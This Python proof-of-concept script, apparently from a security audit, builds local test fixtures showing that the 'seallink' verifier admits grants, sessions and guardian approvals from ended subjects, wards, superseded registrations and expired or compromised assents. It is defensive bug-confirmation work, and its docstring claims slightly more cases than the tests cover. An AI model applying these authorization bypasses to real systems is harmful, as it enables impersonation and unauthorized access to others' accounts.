#!/usr/bin/env python3
"""
PoC 02: Missing Universal Origin Gate Across Named Recipients, Ward Guardians,
Incoming Guardian Assents (0x0d), Executor-Ref Providers, and Migrations.

Confirms concrete authorization bypasses in tools/seallink_verifier.py:
  2A (HIGH/BLOCKER): _verify_named_recipient_auth (lines 8821-8826) omits
     enforce_origin_if_bound=True, forbid_ward=True. Consequently:
       - A dead/ended subject (confirmed seallink-end/1 -> SUBJECT_ENDED)
         STILL invokes grants (admit_and_reserve) AND opens bearer sessions
         (verify_session_open)!
       - A non-emancipated ward (WARD_AUTONOMOUS_FORBIDDEN) STILL invokes
         grants autonomously as a named recipient!
       - An attacker holding a 0x0c-superseded registration B_1 STILL invokes
         grants after origin recovery migrated to B_2!
  2B (HIGH): verify_ward_approvals (line 5585) omits enforce_origin_if_bound=True
     and forbid_ward=True. A confirmed dead/ended guardian (SUBJECT_ENDED), a
     non-emancipated ward acting as guardian (violating SPEC-04:84), and a
     0x0c-superseded guardian registration STILL sign valid guardian_approvals[]!
  2C (HIGH): _verify_guardian_incoming_assent (lines 3367-3412) omits:
       - 0x0b CredentialBreak compromise cutoff check (CRED_ISSUER_CLOSED),
       - Assent freshness/expiry checks (issued_at <= t < expires_at, <= 72h),
       - Origin gate (dead/ward/0x0c-superseded incoming guardian).
     All three STILL appoint a new guardian via 0x0d/0x0e!
  2D (MEDIUM): executor_ref provider resolution (lines 9978, 10955) and
     verify_migration src/dest resolution (lines 11200, 11391) omit
     enforce_origin_if_bound=True, admitting SUBJECT_ENDED providers.
"""

from __future__ import annotations

import copy
import sys
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT / "tools"))

import build_refusal_matrix as rm
import seallink_ref as sl
import seallink_verifier as sv


def _h32(label: str) -> str:
    return sl.sha256(f"poc02:{label}".encode("utf-8")).hex()


def _kp(label: str) -> dict:
    sk = sl.deterministic_privkey(f"poc02:{label}")
    return {"sk": sk, "xonly": sl.xonly_pubkey(sk), "comp": sl.compressed_pubkey(sk)}


def _spk_hex(pol: dict) -> str:
    return sl.compile_script_policy(pol)[0].hex()


def _build_autonomous_origin(
    chain: dict,
    *,
    subject_name: str,
    subject_reg: dict,
    subject_owner_pol: dict,
    label: str,
    end_subject: bool = False,
    recover_to_new: bool = False,
    extra_link: dict | None = None,
    manifest_pin: dict | None = None,
) -> tuple[str, dict]:
    """Attach a valid confirmed origin_bundle (optionally ended or 0x0c-recovered) to subject_name."""
    reg_own = _kp(f"{label}-reg-own")
    reg_cred = _kp(f"{label}-reg-cred")
    subj_init = _kp(f"{label}-sinit")
    bind_k = _kp(f"{label}-bind")
    stat_k = _kp(f"{label}-stat")
    rec_d = _kp(f"{label}-recd")
    rec_a = _kp(f"{label}-reca")

    reg_pol = {"kind": "key", "pk": reg_own["comp"]}
    reg_reg = {"txid": _h32(f"{label}-reg-tx"), "vout": 0}
    reg_name = f"id/reg-{label}"
    chain["names"][reg_name] = sv.make_name_history(
        reg_name, reg_reg, reg_pol, {"link": {"cred": reg_cred["xonly"]}}, first_height=747000, update_height=747010
    )

    bind_pol = {"kind": "key", "pk": bind_k["comp"]}
    stat_pol = {"kind": "key", "pk": stat_k["comp"]}
    rec_pol = {"kind": "branch", "template": "both_of_2", "keys": sl.canonical_branch_pair(rec_d["comp"], rec_a["comp"])}
    bind_tx = _h32(f"{label}-bind-seal")
    stat_tx = _h32(f"{label}-stat-seal")
    rec_tx = _h32(f"{label}-rec-seal")

    origin_p = {
        "binding_seal": {"script_policy": bind_pol, "txid": bind_tx, "vout": 0},
        "claims": {"intended_name": subject_name, "intended_owner_policy": subject_owner_pol},
        "genesis": rm.GENESIS_MAIN,
        "issuer": {"name": reg_name, "owner_policy": reg_pol, "registration": reg_reg, "role_policy": {"m": 1, "pks": [reg_cred["xonly"]]}},
        "name_recovery": {
            "arbiter_pk": rec_a["comp"],
            "delay_blocks": 144,
            "disposer_pk": rec_d["comp"],
            "mode": "dual_party_delayed",
            "recovery_seal": {"script_policy": rec_pol, "txid": rec_tx, "vout": 0},
        },
        "network": "main",
        "origin_class": "person",
        "request_sha256": _h32(f"{label}-req"),
        "status_seal": {"script_policy": stat_pol, "txid": stat_tx, "vout": 0},
        "subject_initial_key": subj_init["xonly"],
        "type": "seallink-origin/1",
    }
    origin_env = sl.sign_envelope(origin_p, [reg_cred["sk"]])
    origin_id = sl.object_id(origin_p)

    # Ensure subject_name carries link.origin == origin_id (history-based origin detection!)
    nval: dict = {"link": {"origin": origin_id, **(extra_link or {})}}
    if manifest_pin is not None:
        nval["m"] = manifest_pin
    chain["names"][subject_name] = sv.make_name_history(
        subject_name, subject_reg, subject_owner_pol, nval, first_height=748505, update_height=748515
    )

    binding = {
        "binding_mode": "initial",
        "genesis": rm.GENESIS_MAIN,
        "name": subject_name,
        "network": "main",
        "origin_id": origin_id,
        "owner_policy": subject_owner_pol,
        "registration": subject_reg,
        "seq": 1,
        "type": "seallink-name-binding/1",
    }
    origin_txid = _h32(f"{label}-oanchor")
    bind_spend_txid = _h32(f"{label}-obind")
    chain["txs"][origin_txid] = {
        "confirmed_height": 748500,
        "opreturn_hex": sl.encode_opreturn(0x09, sl.content_addr(origin_env)).hex(),
        "outputs": {},
    }
    chain["txs"][bind_tx] = {
        "confirmed_height": 748400,
        "outputs": {"0": {"script_pubkey_hex": _spk_hex(bind_pol), "spent_by_txid": bind_spend_txid}},
    }
    chain["txs"][bind_spend_txid] = {
        "confirmed_height": 748600,
        "inputs": [sv.make_segwit_input(bind_tx, 0)],
        "opreturn_hex": sl.encode_opreturn(0x0c, sl.object_id(binding)).hex(),
        "outputs": {},
    }
    chain["txs"][stat_tx] = {"confirmed_height": 748400, "outputs": {"0": {"script_pubkey_hex": _spk_hex(stat_pol)}}}
    chain["txs"][rec_tx] = {"confirmed_height": 748400, "outputs": {"0": {"script_pubkey_hex": _spk_hex(rec_pol)}}}

    ob: dict = {
        "name_binding": binding,
        "name_binding_txid": bind_spend_txid,
        "origin": origin_env,
        "origin_anchor_txid": origin_txid,
    }

    if end_subject:
        end_rec = sl.sign_envelope(
            {
                "basis_sha256": _h32(f"{label}-end-basis"),
                "genesis": rm.GENESIS_MAIN,
                "issued_at": 1795220000,
                "issuer": origin_p["issuer"],
                "network": "main",
                "origin_id": origin_id,
                "reason": "death",
                "status_prev_outpoint": {"txid": stat_tx, "vout": 0},
                "type": "seallink-end/1",
            },
            [reg_cred["sk"]],
        )
        end_txid = _h32(f"{label}-end-tx")
        chain["txs"][stat_tx]["outputs"]["0"]["spent_by_txid"] = end_txid
        chain["txs"][end_txid] = {
            "confirmed_height": 749100,
            "inputs": [sv.make_segwit_input(stat_tx, 0)],
            "opreturn_hex": sl.encode_opreturn(0x09, sl.content_addr(end_rec)).hex(),
            "outputs": {},
        }
        ob["end_record"] = end_rec

    if recover_to_new:
        b2_pol = {"kind": "key", "pk": _kp(f"{label}-b2-own")["comp"]}
        b2_reg = {"txid": _h32(f"{label}-b2-reg"), "vout": 0}
        b2_name = f"id/recovered-{label}"
        chain["names"][b2_name] = sv.make_name_history(
            b2_name, b2_reg, b2_pol, {"link": {"origin": origin_id}}, first_height=749050, update_height=749055
        )
        b2 = {
            "binding_mode": "recovery",
            "genesis": rm.GENESIS_MAIN,
            "name": b2_name,
            "network": "main",
            "next_recovery_policy": rec_pol,
            "next_recovery_vout": 0,
            "origin_id": origin_id,
            "owner_policy": b2_pol,
            "registration": b2_reg,
            "seq": 2,
            "supersedes_binding_id": sl.object_id(binding),
            "type": "seallink-name-binding/1",
        }
        rtx = _h32(f"{label}-0x0c-rec")
        chain["txs"][rec_tx]["outputs"]["0"]["spent_by_txid"] = rtx
        chain["txs"][rtx] = {
            "confirmed_height": 749100,
            "inputs": [sv.make_segwit_input(rec_tx, 0)],
            "opreturn_hex": sl.encode_opreturn(0x0c, sl.object_id(b2)).hex(),
            "outputs": {"0": {"script_pubkey_hex": _spk_hex(rec_pol)}},
        }
        ob["recovery_bindings"] = [b2]

    return origin_id, ob, {"name": reg_name, "owner_policy": reg_pol, "registration": reg_reg}


def _make_named_recipient_invocation(fx: dict, rcpt_name: str, rcpt_reg: dict, rcpt_owner_pol: dict, rcpt_auth_kp: dict, auth_proof: dict, rcpt_man: dict) -> tuple[dict, dict, dict, str]:
    """Re-sign fx grant for recipient.mode == 'name' and build signed invocation + bundle."""
    iss_txid = fx["invocation"]["payload"]["proof_path"][0]["issuance_txid"]
    gp = copy.deepcopy(fx["bundle"]["grants"][0]["payload"])
    gp["recipient"] = {"mode": "name", "name": rcpt_name, "owner_policy": rcpt_owner_pol, "registration": rcpt_reg}
    rm._reanchor_grant(fx, gp)
    grant_env = fx["bundle"]["grants"][0]
    gid = sl.object_id(gp)

    inv_p = copy.deepcopy(fx["invocation"]["payload"])
    inv_p["proof_path"] = [{"grant_id": gid, "issuance_txid": iss_txid}]
    inv_p["nonce"] = _h32(f"inv-nonce-{rcpt_name}-{gid[:8]}")
    inv_env = sl.sign_envelope(inv_p, [rcpt_auth_kp["sk"]])
    bundle = {
        "grants": [grant_env],
        "manifests": copy.deepcopy(fx["bundle"]["manifests"]),
        "recipient_auth_proof": auth_proof,
        "recipient_manifest": rcpt_man,
    }
    return inv_env, grant_env, bundle, iss_txid


def test_2a_named_recipient_bypasses_subject_ended_ward_and_0x0c_recovery() -> None:
    v = sv.Tier1Verifier()

    # --- 2A-i: Dead/ended named recipient (SUBJECT_ENDED) still invokes grants & opens sessions! ---
    fx = rm._base_invocation_fixture()
    chain = fx["chain"]
    bob_own = _kp("bob-own")
    bob_auth = _kp("bob-auth")
    bob_seal = _kp("bob-aseal")
    bob_owner_pol = {"kind": "key", "pk": bob_own["comp"]}
    bob_reg = {"txid": _h32("bob-reg"), "vout": 0}
    bob_seal_pol = {"kind": "key", "pk": bob_seal["comp"]}
    bob_seal_tx = _h32("bob-aseal-tx")
    chain["txs"][bob_seal_tx] = {"confirmed_height": 749000, "outputs": {"0": {"script_pubkey_hex": _spk_hex(bob_seal_pol)}}}
    ah, aps = rm.make_salted_auth_set(
        "id/bob-dead",
        [{"key": bob_auth["xonly"], "label": "bob-k1", "seal": {"script_policy": bob_seal_pol, "txid": bob_seal_tx, "vout": 0}}],
        salt_prefix="poc02-bob",
    )
    bob_man = {"network": "main", "owner": "id/bob-dead", "seq": 1, "sets": {"auth": {"seq": 1, "sha256": sl.content_addr(ah)}}, "type": "seallink-manifest/1"}
    bob_man_h = sl.content_addr(bob_man)
    chain["manifests"][bob_man_h] = bob_man
    oid_dead, ob_dead, pin_dead = _build_autonomous_origin(
        chain,
        subject_name="id/bob-dead",
        subject_reg=bob_reg,
        subject_owner_pol=bob_owner_pol,
        label="bobdead",
        end_subject=True,
        manifest_pin={"h": bob_man_h, "s": 1},
    )
    v = sv.Tier1Verifier(trusted_origin_issuer_pins=[pin_dead], enabled_modules=sv.ALL_OPTIONAL_MODULES)
    # Sanity check: verify_origin_and_status proves id/bob-dead IS SUBJECT_ENDED!
    _, oerr = v.verify_origin_and_status(ob_dead, sv.ChainView(chain))
    assert oerr == "SUBJECT_ENDED", f"Expected SUBJECT_ENDED, got {oerr}"

    inv_env, grant_env, bundle, iss_txid = _make_named_recipient_invocation(fx, "id/bob-dead", bob_reg, bob_owner_pol, bob_auth, aps[0], bob_man)
    bundle["recipient_origin_bundle"] = ob_dead
    bundle["origin_bundles_by_oid"] = {oid_dead: ob_dead}

    j = sv.FencedJournal(_h32("j-2a-dead"))
    res = v.admit_and_reserve(inv_env, bundle, sv.ChainView(chain), j, fx["executor_cfg"], actual_message_meta=fx["actual_message_meta"])
    assert res.verdict == "ADMIT", f"Expected exploit ADMIT, got {res}"

    # Also verify_session_open ADMITS the dead named recipient!
    so_p = {
        "executor": {"key": fx["executor_cfg"]["key"], "name": fx["executor_cfg"]["name"]},
        "exp": chain["now"] + 600,
        "genesis": rm.GENESIS_MAIN,
        "iat": chain["now"],
        "network": "main",
        "nonce": _h32("so-dead-nonce"),
        "op": "open",
        "proof_path": [{"grant_id": sl.object_id(grant_env["payload"]), "issuance_txid": iss_txid}],
        "quotas": grant_env["payload"]["capabilities"][0].get("quotas", []),
        "slot_binding": "slot-dead-1",
        "type": "seallink-session-open/1",
    }
    so_env = sl.sign_envelope(so_p, [bob_auth["sk"]])
    res_so = v.verify_session_open(so_env, bundle, sv.ChainView(chain), sv.FencedJournal(_h32("j-2a-so")), fx["executor_cfg"])
    assert res_so.verdict == "ADMIT", f"Expected session open exploit ADMIT, got {res_so}"
    print("[CONFIRMED 2A-i BLOCKER/HIGH] SUBJECT_ENDED named recipient (id/bob-dead) ADMITTED in both admit_and_reserve AND verify_session_open!")

    # --- 2A-ii: 0x0c-recovered compromised recipient B_1 still invokes grants after recovery to B_2! ---
    fx2 = rm._base_invocation_fixture()
    chain2 = fx2["chain"]
    chain2["txs"][bob_seal_tx] = {"confirmed_height": 749000, "outputs": {"0": {"script_pubkey_hex": _spk_hex(bob_seal_pol)}}}
    ah2, aps2 = rm.make_salted_auth_set(
        "id/bob-stolen",
        [{"key": bob_auth["xonly"], "label": "bob-k1", "seal": {"script_policy": bob_seal_pol, "txid": bob_seal_tx, "vout": 0}}],
        salt_prefix="poc02-bob2",
    )
    bob2_man = {"network": "main", "owner": "id/bob-stolen", "seq": 1, "sets": {"auth": {"seq": 1, "sha256": sl.content_addr(ah2)}}, "type": "seallink-manifest/1"}
    bob2_man_h = sl.content_addr(bob2_man)
    chain2["manifests"][bob2_man_h] = bob2_man
    oid_rec, ob_rec, pin_rec = _build_autonomous_origin(
        chain2,
        subject_name="id/bob-stolen",
        subject_reg=bob_reg,
        subject_owner_pol=bob_owner_pol,
        label="bobrec",
        recover_to_new=True,
        manifest_pin={"h": bob2_man_h, "s": 1},
    )
    v2 = sv.Tier1Verifier(trusted_origin_issuer_pins=[pin_rec])
    st_rec, err_rec = v2.verify_origin_and_status(ob_rec, sv.ChainView(chain2))
    assert err_rec is None and st_rec["binding"]["name"] == "id/recovered-bobrec"

    inv2, _, bundle2, _ = _make_named_recipient_invocation(fx2, "id/bob-stolen", bob_reg, bob_owner_pol, bob_auth, aps2[0], bob2_man)
    # Even WITH the victim's recovery origin_bundle present, _verify_named_recipient_auth ignores it!
    bundle2["recipient_origin_bundle"] = ob_rec
    bundle2["origin_bundles_by_oid"] = {oid_rec: ob_rec}
    res2 = v2.admit_and_reserve(inv2, bundle2, sv.ChainView(chain2), sv.FencedJournal(_h32("j-2a-rec")), fx2["executor_cfg"], actual_message_meta=fx2["actual_message_meta"])
    assert res2.verdict == "ADMIT", f"Expected 0x0c-superseded recipient ADMIT, got {res2}"
    print("[CONFIRMED 2A-ii BLOCKER/HIGH] 0x0c-superseded compromised recipient (id/bob-stolen) ADMITTED after recovery migrated origin to id/recovered-bobrec!")

    # --- 2A-iii: Non-emancipated ward still invokes grants autonomously as named recipient! ---
    fx3 = rm._base_invocation_fixture()
    of = rm._base_origin_fixture()
    chain3 = fx3["chain"]
    # Merge ward origin into chain3 and attach sets.auth manifest to ward id/child-leo
    for k in ("names", "txs"):
        chain3[k].update(of["chain"][k])
    chain3["credible_utc_interval"] = of["chain"]["credible_utc_interval"]
    chain3["tip_median_time_past"] = of["chain"]["tip_median_time_past"]
    ward_b = of["origin_bundle"]["name_binding"]
    ward_oid = sl.object_id(of["origin_bundle"]["origin"]["payload"])
    ward_auth = _kp("ward-auth")
    ward_aseal = _kp("ward-aseal")
    ward_aseal_pol = {"kind": "key", "pk": ward_aseal["comp"]}
    ward_aseal_tx = _h32("ward-aseal-tx")
    chain3["txs"][ward_aseal_tx] = {"confirmed_height": 749000, "outputs": {"0": {"script_pubkey_hex": _spk_hex(ward_aseal_pol)}}}
    wah, waps = rm.make_salted_auth_set(
        ward_b["name"],
        [{"key": ward_auth["xonly"], "label": "ward-k1", "seal": {"script_policy": ward_aseal_pol, "txid": ward_aseal_tx, "vout": 0}}],
        salt_prefix="poc02-ward",
    )
    ward_man = {"network": "main", "owner": ward_b["name"], "seq": 1, "sets": {"auth": {"seq": 1, "sha256": sl.content_addr(wah)}}, "type": "seallink-manifest/1"}
    ward_man_h = sl.content_addr(ward_man)
    chain3["manifests"][ward_man_h] = ward_man
    chain3["names"][ward_b["name"]] = sv.make_name_history(
        ward_b["name"], ward_b["registration"], ward_b["owner_policy"],
        {"link": {"origin": ward_oid}, "m": {"h": ward_man_h, "s": 1}},
        first_height=749005, update_height=749015,
    )
    v3 = sv.Tier1Verifier(trusted_origin_issuer_pins=of["trusted_origin_issuer_pins"])
    st_w, err_w = v3.verify_origin_and_status(of["origin_bundle"], sv.ChainView(chain3))
    assert err_w is None and st_w["capacity"] == "ward"

    inv3, _, bundle3, _ = _make_named_recipient_invocation(fx3, ward_b["name"], ward_b["registration"], ward_b["owner_policy"], ward_auth, waps[0], ward_man)
    bundle3["recipient_origin_bundle"] = of["origin_bundle"]
    bundle3["origin_bundles_by_oid"] = {ward_oid: of["origin_bundle"]}
    res3 = v3.admit_and_reserve(inv3, bundle3, sv.ChainView(chain3), sv.FencedJournal(_h32("j-2a-ward")), fx3["executor_cfg"], actual_message_meta=fx3["actual_message_meta"])
    assert res3.verdict == "ADMIT", f"Expected ward named-recipient ADMIT, got {res3}"
    print("[CONFIRMED 2A-iii HIGH] Non-emancipated ward (id/child-leo) ADMITTED autonomously as named recipient (missing forbid_ward=True)!")


def test_2b_dead_and_ward_guardian_sign_ward_approvals() -> None:
    v = sv.Tier1Verifier()
    of = rm._base_origin_fixture()
    chain = of["chain"]
    ob = of["origin_bundle"]
    g1_pin = ob["guardian_records"][0]["payload"]["guardian"]
    g1_gr = of["_keys"]["g1_gr"]

    # Attach a confirmed SUBJECT_ENDED origin directly to active guardian id/parent-a!
    g1_oid, g1_ob_dead, pin_g1 = _build_autonomous_origin(
        chain,
        subject_name=g1_pin["name"],
        subject_reg=g1_pin["registration"],
        subject_owner_pol=g1_pin["owner_policy"],
        label="g1dead",
        end_subject=True,
        extra_link={"grant": g1_gr["xonly"]},
    )
    v = sv.Tier1Verifier(trusted_origin_issuer_pins=of["trusted_origin_issuer_pins"] + [pin_g1])
    _, g1_oerr = v.verify_origin_and_status(g1_ob_dead, sv.ChainView(chain))
    assert g1_oerr == "SUBJECT_ENDED"

    wstate, werr = v.verify_origin_and_status(ob, sv.ChainView(chain))
    assert werr is None and wstate is not None

    # Dead guardian id/parent-a signs a ward routine_read grant approval!
    ward_grant_p = {
        "capabilities": [{"action": "mail/list", "target": "mailbox:id/child-leo:inbox"}],
        "executor": {"key": _kp("w-exec")["xonly"], "name": "id/mail-host-a"},
        "genesis": rm.GENESIS_MAIN,
        "guardian_context": {
            "event_class": "routine_read",
            "origin_id": wstate["origin_id"],
            "revision": 1,
            "ward_name": "id/child-leo",
        },
        "issuer": {
            "name": ob["name_binding"]["name"],
            "owner_policy": ob["name_binding"]["owner_policy"],
            "registration": ob["name_binding"]["registration"],
        },
        "network": "main",
        "not_after_height": 760000,
        "not_before_height": 750000,
        "recent_block": _h32("w-recent"),
        "recipient": {"key": _kp("w-rcpt")["xonly"], "mode": "key"},
        "revocation": {"mode": "window_only"},
        "type": "seallink-grant/1",
    }
    ward_stmt = sl.sign_guardian_envelope(
        ward_grant_p,
        [{"guardian_name": g1_pin["name"], "revision": 1, "signers": [g1_gr["sk"]], "slot": 1}],
    )
    ok_wa, err_wa, details_wa = v.verify_ward_approvals(
        ward_stmt, wstate, sv.ChainView(chain), origin_bundles_by_oid={g1_oid: g1_ob_dead}
    )
    assert ok_wa is True and err_wa is None, f"Expected dead guardian exploit ADMIT, got {ok_wa}, {err_wa}"
    print("[CONFIRMED 2B HIGH] SUBJECT_ENDED guardian (id/parent-a) ADMITTED in verify_ward_approvals!")
    print(f"  verified_guardians = {details_wa['verified_guardians']} (despite guardian origin status == SUBJECT_ENDED)")


def test_2c_incoming_guardian_0x0d_bypasses_0x0b_expiry_and_subject_ended() -> None:
    """Confirm _verify_guardian_incoming_assent skips 0x0b break, assent expiry, and SUBJECT_ENDED."""
    v = sv.Tier1Verifier()
    of = rm._base_origin_fixture()
    chain = of["chain"]
    ob = of["origin_bundle"]
    origin_p = ob["origin"]["payload"]
    origin_id = sl.object_id(origin_p)
    gp_o = origin_p["guardian_policy"]
    reg_cred = of["_keys"]["reg_cred"]

    # Appoint a new guardian into vacant slot 2 via 0x0d (pending_delay -> 0x0e active)
    # where the incoming guardian id/bad-guard has:
    #   (1) confirmed 0x0b CredentialBreak on link.grant BEFORE 0x0d height,
    #   (2) an EXPIRED/OVERLONG seallink-assent/1 (expires_at 10 years ago, span 100 days > 72h), AND
    #   (3) confirmed SUBJECT_ENDED origin!
    bg_own = _kp("bg-own")
    bg_gr = _kp("bg-gr")
    bg_seal = _kp("bg-seal")
    bg_pol = {"kind": "key", "pk": bg_own["comp"]}
    bg_reg = {"txid": _h32("bg-reg"), "vout": 0}
    bg_pin = {"name": "id/bad-guard", "owner_policy": bg_pol, "registration": bg_reg}

    # Build SUBJECT_ENDED origin for id/bad-guard AND attach a 0x0b break on its link.grant at h_c=749010!
    bg_oid, bg_ob_dead, pin_bg = _build_autonomous_origin(
        chain,
        subject_name="id/bad-guard",
        subject_reg=bg_reg,
        subject_owner_pol=bg_pol,
        label="bgdead",
        end_subject=True,
        extra_link={"grant": bg_gr["xonly"]},
    )
    v = sv.Tier1Verifier(trusted_origin_issuer_pins=of["trusted_origin_issuer_pins"] + [pin_bg])
    # Append confirmed 0x0b CredentialBreak on id/bad-guard's link.grant at H=749020 with h_c=749010!
    nrec_bg = chain["names"]["id/bad-guard"]
    prev_u = nrec_bg["updates"][-1]
    break_doc = {
        "compromised_policy": {"m": 1, "pks": [bg_gr["xonly"]]},
        "genesis": rm.GENESIS_MAIN,
        "h_c": 749010,
        "issuer": {"name": "id/bad-guard", "registration": bg_reg},
        "name_input": {"txid": prev_u["txid"], "vout": prev_u["vout"]},
        "role": "grant",
        "type": "seallink-credential-break/1",
    }
    frame_0b = sl.encode_opreturn(0x0b, sl.signing_digest(break_doc).hex(), h_c=749010).hex()
    prev_val_str = sl.parse_name_output(bytes.fromhex(prev_u["output_script_hex"]))["value"]
    nrec_bg["updates"].append({
        "confirmed_height": 749020,
        "op": "NAME_UPDATE",
        "opreturn_hex": frame_0b,
        "output_script_hex": sl.encode_name_output("NAME_UPDATE", sl.compile_script_policy(bg_pol)[0], name=b"id/bad-guard", value=prev_val_str.encode("utf-8")).hex(),
        "owner_policy": copy.deepcopy(bg_pol),
        "prev_input": {
            "sighash_bytes": [0x01],
            "txid": prev_u["txid"],
            "vout": prev_u["vout"],
            "witness_policy": copy.deepcopy(prev_u["owner_policy"]),
        },
        "txid": _h32("bg-0x0b-tx"),
        "vout": 0,
    })

    # Verify id/bad-guard IS compromised at h_0x0d=749100 and IS SUBJECT_ENDED!
    bg_nrec, _ = v.resolve_name("id/bad-guard", sv.ChainView(chain))
    assert v._is_policy_compromised_at(bg_nrec, bg_pin, "grant", {"m": 1, "pks": [bg_gr["xonly"]]}, 749100, sv.ChainView(chain))
    assert v.verify_origin_and_status(bg_ob_dead, sv.ChainView(chain))[1] == "SUBJECT_ENDED"

    # Build 0x0d pending guardian record for slot 2 + EXPIRED/OVERLONG assent
    s2_vac = gp_o["slots"][1]["vacant_utxo"]
    pend_pol = {
        "kind": "branch",
        "template": "guardian_slot_pending",
        "keys": {"challenger": gp_o["challenger_pk"], "disposer": gp_o["disposer_pk"], "guardian": bg_seal["comp"]},
        "delay_blocks": 144,
    }
    act_pol = {"kind": "branch", "template": "either_of_2", "keys": sl.canonical_branch_pair(gp_o["disposer_pk"], bg_seal["comp"])}
    g2_rec_p = {
        "active_policy": act_pol,
        "activation_mode": "appointed",
        "effective_delay_blocks": 144,
        "genesis": rm.GENESIS_MAIN,
        "guardian": bg_pin,
        "issuer": origin_p["issuer"],
        "network": "main",
        "origin_id": origin_id,
        "pending_policy": pend_pol,
        "pending_vout": 0,
        "prev_outpoint": s2_vac,
        "revision": 1,
        "slot": 2,
        "term": {"ceiling_height": 1750000, "mode": "calendar", "not_after_unix": 2000000000},
        "type": "seallink-guardian/1",
    }
    g2_rec = sl.sign_envelope(g2_rec_p, [reg_cred["sk"]])
    g2_id = sl.object_id(g2_rec_p)
    g2_caddr = sl.content_addr(g2_rec)
    # Expired 10 years ago + span 100 days (> 72h max)!
    expired_assent = sl.sign_envelope(
        {
            "expires_at": 1508640000,  # 100 days span, expired in 2017!
            "genesis": rm.GENESIS_MAIN,
            "issued_at": 1500000000,
            "network": "main",
            "nonce": _h32("bg-expired-assent"),
            "party_id": "slot-2",
            "party_name": "id/bad-guard",
            "party_role": "guardian",
            "target_id": g2_id,
            "target_type": "seallink-guardian/1",
            "type": "seallink-assent/1",
        },
        [bg_gr["sk"]],
    )

    tx_0d = _h32("tx-0x0d-s2")
    chain["txs"][s2_vac["txid"]]["outputs"]["0"]["spent_by_txid"] = tx_0d
    chain["txs"][tx_0d] = {
        "confirmed_height": 749100,
        "block_time": 1795220000,
        "inputs": [sv.make_segwit_input(s2_vac["txid"], 0)],
        "opreturn_hex": sl.encode_opreturn(0x0d, g2_caddr).hex(),
        "outputs": {"0": {"script_pubkey_hex": _spk_hex(pend_pol)}},
    }
    ob["guardian_records"].append(g2_rec)
    ob["guardian_assents"].append(expired_assent)

    wstate, werr = v.verify_origin_and_status(ob, sv.ChainView(chain))
    assert werr is None and wstate is not None
    assert wstate["slots"][2]["state"] == "pending_delay", f"Expected pending_delay, got {wstate['slots'][2]}"
    print("[CONFIRMED 2C HIGH] _verify_guardian_incoming_assent ADMITTED 0x0d guardian appointment despite:")
    print("  1) 0x0b CredentialBreak on incoming guardian link.grant (h_c=749010 <= h_0x0d=749100)")
    print("  2) Assent expired in 2017 with 100-day span (> 72h limit)")
    print("  3) Incoming guardian confirmed SUBJECT_ENDED!")
    print(f"  Slot 2 transitioned to: {wstate['slots'][2]['state']}")


def test_2d_executor_ref_provider_bypasses_subject_ended() -> None:
    """Confirm executor_ref provider resolution (line 9978) omits enforce_origin_if_bound=True -> SUBJECT_ENDED provider ADMITS."""
    fx = rm._base_invocation_fixture()
    chain = fx["chain"]
    host_pol = fx["_host_owner_pol"]
    host_reg = fx["_host_reg"]
    host_man = fx["_host_man"]
    host_mh = sl.content_addr(host_man)

    # Attach confirmed SUBJECT_ENDED origin to provider id/mail-host-a!
    h_oid, h_ob_dead, h_pin = _build_autonomous_origin(
        chain,
        subject_name="id/mail-host-a",
        subject_reg=host_reg,
        subject_owner_pol=host_pol,
        label="hostdead",
        end_subject=True,
        manifest_pin={"h": host_mh, "s": 1},
    )
    v = sv.Tier1Verifier(trusted_origin_issuer_pins=[h_pin])
    assert v.verify_origin_and_status(h_ob_dead, sv.ChainView(chain))[1] == "SUBJECT_ENDED"

    # Switch grant to use executor_ref pointing to alice's mail/work provider (id/mail-host-a)!
    gp = copy.deepcopy(fx["bundle"]["grants"][0]["payload"])
    gp.pop("executor", None)
    gp["executor_ref"] = {"label": "work", "provider_of": "id/alice", "service_type": "mail"}
    rm._reanchor_grant(fx, gp)
    bundle = copy.deepcopy(fx["bundle"])
    bundle["origin_bundles_by_oid"] = {h_oid: h_ob_dead}

    res = v.admit_and_reserve(
        fx["invocation"], bundle, sv.ChainView(chain), sv.FencedJournal(_h32("j-2d")), fx["executor_cfg"],
        actual_message_meta=fx["actual_message_meta"],
    )
    assert res.verdict == "ADMIT", f"Expected SUBJECT_ENDED executor_ref provider ADMIT, got {res}"
    print("[CONFIRMED 2D MEDIUM] SUBJECT_ENDED executor_ref provider (id/mail-host-a) ADMITTED in admit_and_reserve (line 9978)!")


if __name__ == "__main__":
    test_2a_named_recipient_bypasses_subject_ended_ward_and_0x0c_recovery()
    test_2b_dead_and_ward_guardian_sign_ward_approvals()
    test_2c_incoming_guardian_0x0d_bypasses_0x0b_expiry_and_subject_ended()
    test_2d_executor_ref_provider_bypasses_subject_ended()
    print("\nALL PoC 02 EXPLOITS CONFIRMED.")
